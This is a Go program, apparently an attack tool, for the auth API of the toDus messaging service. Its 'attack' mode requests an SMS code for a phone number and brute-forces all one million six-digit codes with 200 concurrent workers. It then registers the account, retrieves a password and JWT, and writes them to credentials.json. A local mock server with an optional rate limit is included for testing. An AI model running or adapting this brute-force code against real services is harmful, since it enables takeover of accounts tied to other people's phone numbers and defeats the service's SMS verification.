package main

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

const (
	authBase    = "auth.todus.cu" // localhost (mock)
	authVersion = "21846"
	domain      = "im.todus.cu"
	phone       = "56795360" // ← número de prueba, 8 dígitos sin 53
)

// ── protobuf wire-format mínimo ──────────────────────────────────────

func encodeVarint(n uint64) []byte {
	var out []byte
	for {
		b := byte(n & 0x7F)
		n >>= 7
		if n != 0 {
			out = append(out, b|0x80)
		} else {
			return append(out, b)
		}
	}
}

func encodeString(field int, s string) []byte {
	b := []byte(s)
	tag := encodeVarint(uint64(field<<3 | 2))
	return append(append(tag, encodeVarint(uint64(len(b)))...), b...)
}

func decodeVarint(data []byte, pos int) (uint64, int) {
	var result uint64
	var shift uint
	for {
		b := data[pos]
		pos++
		result |= uint64(b&0x7F) << shift
		if b&0x80 == 0 {
			return result, pos
		}
		shift += 7
	}
}

func decodeMessage(data []byte) (map[int][][]byte, error) {
	fields := map[int][][]byte{}
	pos := 0
	for pos < len(data) {
		tag, p := decodeVarint(data, pos)
		pos = p
		fn, wt := int(tag>>3), int(tag&0x07)
		switch wt {
		case 0:
			v, p := decodeVarint(data, pos)
			pos = p
			fields[fn] = append(fields[fn], encodeVarint(v))
		case 2:
			ln, p := decodeVarint(data, pos)
			pos = p
			if pos+int(ln) > len(data) {
				return nil, fmt.Errorf("protobuf truncado")
			}
			fields[fn] = append(fields[fn], data[pos:pos+int(ln)])
			pos += int(ln)
		case 1:
			pos += 8
		case 5:
			pos += 4
		default:
			return nil, fmt.Errorf("wire_type desconocido: %d", wt)
		}
	}
	return fields, nil
}

// ── HTTP ─────────────────────────────────────────────────────────────

var httpClient = &http.Client{
	Timeout: 45 * time.Second,
	Transport: &http.Transport{
		MaxIdleConns:        1000,
		MaxIdleConnsPerHost: 1000,
		MaxConnsPerHost:     1000,
		IdleConnTimeout:     90 * time.Second,
	},
}

func postPB(path string, body []byte) ([]byte, error) {
	req, err := http.NewRequest("POST", authBase+path, bytes.NewReader(body))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("X-Requested-With", "XMLHttpRequest")
	req.Header.Set("Origin", "https://web.todus.cu")
	req.Header.Set("Referer", "https://web.todus.cu/")
	req.Header.Set("User-Agent",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "+
			"(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	data, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != 200 {
		return nil, fmt.Errorf("[%s] HTTP %d: %s", path, resp.StatusCode,
			strings.TrimSpace(string(data)))
	}
	return data, nil
}

// ── API (intacta) ─────────────────────────────────────────────────────

func reserve(phone, clientToken string) error {
	body := append(encodeString(1, "53"+phone), encodeString(2, clientToken)...)
	_, err := postPB("/v2/auth/users.reserve", body)
	return err
}

func register(phone, code, clientToken string) (passwd, toDusID, alias string, err error) {
	body := append(encodeString(1, "53"+phone), encodeString(2, clientToken)...)
	body = append(body, encodeString(3, code)...)
	data, err := postPB("/v2/auth/users.register", body)
	if err != nil {
		return "", "", "", err
	}
	f, err := decodeMessage(data)
	if err != nil {
		return "", "", "", err
	}
	if v, ok := f[1]; ok && len(v) > 0 {
		passwd = string(v[0])
	}
	if passwd == "" {
		return "", "", "", fmt.Errorf("users.register: sin passwd")
	}
	if v, ok := f[2]; ok && len(v) > 0 {
		sub, _ := decodeMessage(v[0])
		if x, ok := sub[1]; ok && len(x) > 0 {
			alias = string(x[0])
		}
		if x, ok := sub[6]; ok && len(x) > 0 {
			toDusID = string(x[0])
		}
	}
	return passwd, toDusID, alias, nil
}

func getToken(username, passwd string) (string, error) {
	body := append(encodeString(1, username), encodeString(2, passwd)...)
	body = append(body, encodeString(3, authVersion)...)
	data, err := postPB("/v2/auth/token", body)
	if err != nil {
		return "", err
	}
	f, err := decodeMessage(data)
	if err != nil {
		return "", err
	}
	if v, ok := f[2]; ok && len(v) > 0 {
		return string(v[0]), nil
	}
	return "", fmt.Errorf("token: sin tokenString")
}

// ── FUERZA BRUTA con gorutinas + barra de progreso ───────────────────

const (
	workers      = 200
	timeoutTotal = 4 * time.Minute
	codeSpace    = 1_000_000 // 000000..999999
)

func registerOK(phone, code, clientToken string) (bool, error) {
	passwd, _, _, err := register(phone, code, clientToken)
	if err != nil {
		return false, err
	}
	return passwd != "", nil
}

func bruteForce(phone, clientToken string) (string, bool) {
	ctx, cancel := context.WithTimeout(context.Background(), timeoutTotal)
	defer cancel()

	chunk := codeSpace / workers
	var (
		wg       sync.WaitGroup
		found    atomic.Bool
		result   atomic.Value
		attempts atomic.Int64
		errors   atomic.Int64
	)

	start := time.Now()
	sem := make(chan struct{}, workers)

	// ── gorutina de progreso en vivo ─────────────────────────────
	progressDone := make(chan struct{})
	go func() {
		defer close(progressDone)
		t := time.NewTicker(2 * time.Second) // cámbialo a 500ms o 1s si quieres más frecuencia
		defer t.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-t.C:
				n := attempts.Load()
				e := errors.Load()
				el := time.Since(start)
				rate := float64(n) / el.Seconds()
				pct := float64(n) / float64(codeSpace) * 100
				var eta time.Duration
				if rate > 0 {
					eta = time.Duration(float64(codeSpace-int(n)) / rate * float64(time.Second))
				}
				filled := int(pct / 5) // barra de 20 chars
				if filled > 20 {
					filled = 20
				}
				bar := strings.Repeat("#", filled) + strings.Repeat("-", 20-filled)
				fmt.Printf("\r[%s] %7d/%d (%5.2f%%) | %4.0f req/s | ETA %4s | err=%d   ",
					bar, n, codeSpace, pct, rate, eta.Round(time.Second), e)
			}
		}
	}()
	// ─────────────────────────────────────────────────────────────

	for w := 0; w < workers; w++ {
		lo := w * chunk
		hi := lo + chunk
		if w == workers-1 {
			hi = codeSpace
		}
		wg.Add(1)
		go func(lo, hi int) {
			defer wg.Done()
			for i := lo; i < hi; i++ {
				if ctx.Err() != nil || found.Load() {
					return
				}
				code := fmt.Sprintf("%06d", i)

				sem <- struct{}{}
				ok, err := registerOK(phone, code, clientToken)
				<-sem

				attempts.Add(1)
				if err != nil {
					errors.Add(1)
					if errors.Load()%100 == 0 {
						time.Sleep(200 * time.Millisecond)
					}
					continue
				}
				if ok {
					if found.CompareAndSwap(false, true) {
						result.Store(code)
						cancel()
					}
					return
				}
			}
		}(lo, hi)
	}

	wg.Wait()
	cancel()       // detiene la gorutina de progreso
	<-progressDone // espera a que termine antes del resumen
	fmt.Println()  // salta la línea de la barra

	elapsed := time.Since(start)
	rate := float64(attempts.Load()) / elapsed.Seconds()
	fmt.Printf("RESULTADO: intentos=%d errores=%d tiempo=%s rate=%.0f req/s\n",
		attempts.Load(), errors.Load(), elapsed.Round(time.Millisecond), rate)

	if found.Load() {
		fmt.Print("\a") // campana del terminal al acertar
		return result.Load().(string), true
	}
	return "", false
}

// ── MOCK LOCAL ────────────────────────────────────────────────────────

func runMock(secret string, rateLimitPerSec int) {
	mux := http.NewServeMux()
	var mu sync.Mutex
	lastReset := time.Now()
	var count int

	allow := func() bool {
		if rateLimitPerSec <= 0 {
			return true
		}
		mu.Lock()
		defer mu.Unlock()
		now := time.Now()
		if now.Sub(lastReset) >= time.Second {
			lastReset = now
			count = 0
		}
		if count >= rateLimitPerSec {
			return false
		}
		count++
		return true
	}

	mux.HandleFunc("/v2/auth/users.reserve", func(w http.ResponseWriter, r *http.Request) {
		if !allow() {
			http.Error(w, "rate limit", http.StatusTooManyRequests)
			return
		}
		body, _ := io.ReadAll(r.Body)
		f, err := decodeMessage(body)
		if err != nil || len(f[1]) == 0 || len(f[2]) == 0 {
			http.Error(w, "bad reserve", http.StatusBadRequest)
			return
		}
		w.WriteHeader(200)
	})

	mux.HandleFunc("/v2/auth/users.register", func(w http.ResponseWriter, r *http.Request) {
		if !allow() {
			http.Error(w, "rate limit", http.StatusTooManyRequests)
			return
		}
		body, _ := io.ReadAll(r.Body)
		f, err := decodeMessage(body)
		if err != nil || len(f[3]) == 0 {
			http.Error(w, "bad register", http.StatusBadRequest)
			return
		}
		code := string(f[3][0])
		if code != secret {
			http.Error(w, "invalid code", http.StatusUnauthorized)
			return
		}
		sub := append(encodeString(1, "mockalias"), encodeString(6, "mocktoduid")...)
		resp := append(encodeString(1, "mockpasswd"),
			encodeString(2, string(sub))...)
		w.WriteHeader(200)
		w.Write(resp)
	})

	mux.HandleFunc("/v2/auth/token", func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		f, err := decodeMessage(body)
		if err != nil || len(f[1]) == 0 || len(f[2]) == 0 {
			http.Error(w, "bad token", http.StatusBadRequest)
			return
		}
		resp := encodeString(2, "mock-jwt-token")
		w.WriteHeader(200)
		w.Write(resp)
	})

	fmt.Println("Mock escuchando en http://127.0.0.1:8080 (secret=", secret, ")")
	_ = http.ListenAndServe("127.0.0.1:8080", mux)
}

// ── main ─────────────────────────────────────────────────────────────

func main() {
	reader := bufio.NewReader(os.Stdin)

	mode := "normal"
	if len(os.Args) > 1 {
		mode = os.Args[1]
	}
	if mode == "mock" {
		secret := "123456"
		rate := 0
		if len(os.Args) > 2 {
			secret = os.Args[2]
		}
		if len(os.Args) > 3 {
			fmt.Sscanf(os.Args[3], "%d", &rate)
		}
		runMock(secret, rate)
		return
	}

	clientToken := fmt.Sprintf("%d-%d", time.Now().UnixNano(), os.Getpid())

	fmt.Println("Pidiendo SMS...")
	if err := reserve(phone, clientToken); err != nil {
		fmt.Println("Error reserve:", err)
		os.Exit(1)
	}

	if mode == "attack" {
		fmt.Println("Iniciando fuerza bruta con gorutinas...")
		code, ok := bruteForce(phone, clientToken)
		if !ok {
			fmt.Println("No encontrado")
			os.Exit(1)
		}
		fmt.Println("Código encontrado:", code)
		passwd, toDusID, alias, err := register(phone, code, clientToken)
		if err != nil {
			fmt.Println("Error register:", err)
			os.Exit(1)
		}
		fmt.Println("passwd:", passwd)
		username := "53" + phone
		token, err := getToken(username, passwd)
		if err != nil {
			fmt.Println("Error token:", err)
			os.Exit(1)
		}
		fmt.Println("JWT:", token)
		creds := map[string]string{
			"phone": phone, "username": username, "passwd": passwd,
			"token": token, "toDusId": toDusID, "alias": alias,
			"clientToken": clientToken, "code": code,
		}
		out, _ := json.MarshalIndent(creds, "", "  ")
		_ = os.WriteFile("credentials.json", out, 0o600)
		fmt.Println("Guardado credentials.json")
		return
	}

	// Flujo normal: pide el código SMS por consola
	fmt.Print("Código SMS: ")
	code, _ := reader.ReadString('\n')
	code = strings.TrimSpace(code)

	passwd, toDusID, alias, err := register(phone, code, clientToken)
	if err != nil {
		fmt.Println("Error register:", err)
		os.Exit(1)
	}
	fmt.Println("passwd:", passwd)

	username := "53" + phone
	token, err := getToken(username, passwd)
	if err != nil {
		fmt.Println("Error token:", err)
		os.Exit(1)
	}
	fmt.Println("JWT:", token)

	creds := map[string]string{
		"phone":       phone,
		"username":    username,
		"passwd":      passwd,
		"token":       token,
		"toDusId":     toDusID,
		"alias":       alias,
		"clientToken": clientToken,
	}
	out, _ := json.MarshalIndent(creds, "", "  ")
	if err := os.WriteFile("credentials.json", out, 0o600); err != nil {
		fmt.Println("Error guardando:", err)
		os.Exit(1)
	}
	fmt.Println("Guardado credentials.json")
}
